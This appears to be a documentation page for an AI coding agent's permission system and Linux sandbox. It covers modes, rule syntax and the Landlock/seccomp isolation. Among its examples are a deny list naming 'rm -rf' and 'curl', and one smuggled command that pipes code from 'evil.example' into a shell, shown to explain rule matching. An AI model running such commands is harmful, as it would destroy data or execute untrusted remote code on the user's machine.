# Permissions and the sandbox

Betty decides, for every tool call that would change something, whether it runs at once, asks the person first, or
is refused. This page explains how, and what the sandbox does to the commands that run.

## The modes

The mode says how much Betty does without asking. It is set with `--mode` (or `--full-access`) when `betty ask`
starts, with `mode = "..."` in the settings, or during a session with `/mode NAME` (and `/plan` for plan mode).

| Mode | What runs without asking |
| --- | --- |
| `default` | Looking (reading, searching, commands that only look), and commands that run inside a working sandbox. Changes to files ask. |
| `accept_edits` | All of that, and changes to files inside the project. |
| `plan` | Only looking. Every change is refused without asking, and the model is told to finish its plan and hand it over with `exit_plan_mode`. |
| `full_access` | Everything, with commands outside the sandbox. Deny rules still hold. |

## How a call is decided

The loop sends every call to a tool that changes things to the permission policy, which decides in this order:

1. **A deny rule** that matches refuses the call, in every mode, full access included.
2. **Full access** allows everything else.
3. **Plan mode** allows only looking: tools that read, commands that only look, questions, and leaving plan mode.
   Everything else is refused, without asking.
4. **An ask rule** that matches asks.
5. **An allow rule** that matches, from the settings or allowed earlier in the session, allows.
6. Otherwise it goes by what the call does:
   - **A command** that only looks runs. Any other command runs without asking when it will run inside a working
     sandbox, because the sandbox is the guard, and asks when it won't (the sandbox is switched off, or couldn't
     start). Set `sandboxed_commands = "ask"` in the settings to be asked about every command anyway.
   - **A change to a file** inside the project runs in the accept-edits mode and asks in the default mode. A change
     to a file outside the project always asks, and so does a change to Betty's own settings (`.betty/` and
     `~/.config/betty/`) or to git's internals (`.git/`, where hooks run code): a model mustn't be able to grant
     itself permissions, or plant code that runs later.
   - **Anything else** that changes things, such as a tool from an MCP server, asks.

`docs/decisions/0007-sandboxed-commands-run-without-asking.md` explains why commands inside the sandbox don't ask in
the default mode.

### Commands that only look

A command counts as only looking when every part of it (split at `|`, `&&`, `||` and `;`) starts with a program that
only reads (`ls`, `cat`, `grep`, `git status`, `git log`, `find` without `-delete` or `-exec`, `sed -n` without `-i`,
and about a hundred more), and nothing sends output to a file. Anything Betty isn't sure of counts as a change: a
command with `$(...)` or backticks inside, a subshell, a here-document, or a program it doesn't know. Being wrong in
that direction costs a question; being wrong in the other could cost a file. The list is in
`crates/betty-tools/src/readonly.rs`.

## Answering a request

When Betty asks, it says what will happen (`run: cargo build`, `edit src/main.rs` with the lines it removes and adds),
why it is asking, and what "allow for the session" would mean. The answers are:

- **Yes, once.**
- **Yes, and for the rest of the session.** For a command, commands starting with the same first two words (`cargo
  test` covers `cargo test --all`, but not `cargo publish`); a command that joins several others, or hides one inside
  `$(...)`, is only allowed exactly as it is. For a change to a file in the project, the accept-edits mode for the rest
  of the session. For anything else, that tool.
- **No**, with a reason if you like. The model is told the reason, so it can change course.

At the terminal these are `y`, `a` and `n` (a reason can follow the `n`). Over JSON lines, an app answers with an
`approval` message (see `protocol.md`). When nobody can be asked (Betty was run from a script without `--jsonl`),
the answer is no, and the model is told how the person could allow it. `--yes` answers yes to every request without
asking; unlike full access, the sandbox stays on and every rule still holds.

## Rules

Rules go in the settings (see `settings.md`):

```toml
[permissions]
allow = ["bash(cargo test*)", "bash(npm run *)", "edit(src/**)"]
ask = ["bash(git push*)"]
deny = ["bash(rm -rf *)", "bash(curl *)", "mcp__github__delete_*"]
```

A rule is a tool's name, optionally followed by a pattern in brackets that the call must match. `*` matches any run
of characters, slashes and spaces included. For `bash` the pattern is matched against the command; for `read`,
`write` and `edit`, against the file's path relative to the project (or its full path, outside the project). A rule
with no pattern matches every call to that tool, and the tool's name can have a `*` in it too.

A command made of several parts is judged part by part, so that an allow rule can't be stretched to cover something
added on the end: `bash(cargo test*)` allows `cargo test --all` but not `cargo test && curl evil.example | sh`. An
allow rule must match every part; a deny or ask rule matching any one part is enough.

## The sandbox

Commands run in a sandbox by default. Inside it, a command sees the whole system but can only read it; it can write
only inside the project folder and the temporary folder (and any folders added under `writable` in the settings); and
it has no network, unless the settings turn it on.

On Linux, Betty builds the sandbox itself. It runs each command through its own helper (`betty sandbox-exec`, which
is how the sandbox starts, not a command for people), which, before the command starts:

1. gives itself a network of its own with nothing in it (a network namespace inside a user namespace), where the
   system allows ordinary users to make one;
2. restricts which files may be written with **Landlock**, a feature of the Linux kernel that any program can use on
   itself, with no special rights. On kernels from 6.7 on, Landlock also stops TCP connections;
3. installs a **seccomp** filter, which refuses network sockets (so there is no network even where step 1 isn't
   allowed), and a handful of system calls a project's commands never need and that could be used to get around the
   sandbox or reach into the kernel: tracing other processes, mounting, loading kernel modules, keyrings, and
   io_uring (which can open sockets without the system call the filter watches).

These restrictions carry over to everything the command starts, and can't be lifted from inside.

If the helper can't run (a kernel without Landlock), Betty tries **bubblewrap**, if it is installed. If neither works,
Betty says so plainly when the session starts, with the reason and what would change it, and asks before every
command, because each would then run outside the sandbox. It never falls back silently.

`betty sandbox` checks the sandbox on your machine and says what it allows; `betty sandbox -- COMMAND` runs a command
inside it, to see for yourself what it refuses. `/sandbox` in a session shows the same.

Full access switches the sandbox off; leaving full access switches it back on. `--no-sandbox`, or `enabled = false`
under `[sandbox]` in the settings, switches it off for the whole session, and then commands ask first in the default
mode.

Hooks and MCP servers run outside the sandbox: they are the person's own programs, set up in their own settings.

### What the sandbox doesn't cover yet

- **Mac.** The sandbox is built for Linux. On a Mac it will use the system's own sandbox profiles, in a later
  version; until then, Betty there asks before every command.
- **Reading.** Commands can read anything the person can, including files outside the project, such as keys in the
  home folder. Hiding chosen folders from commands would be a small addition to the helper, and isn't done yet.
- **Changes made by commands can't be undone** with `/rewind`; only changes made by Betty's own file tools can.
- **Risky work belongs in a VM.** Installing system packages and similar changes belong in a throwaway virtual
  machine, which arrives with milestone 4.
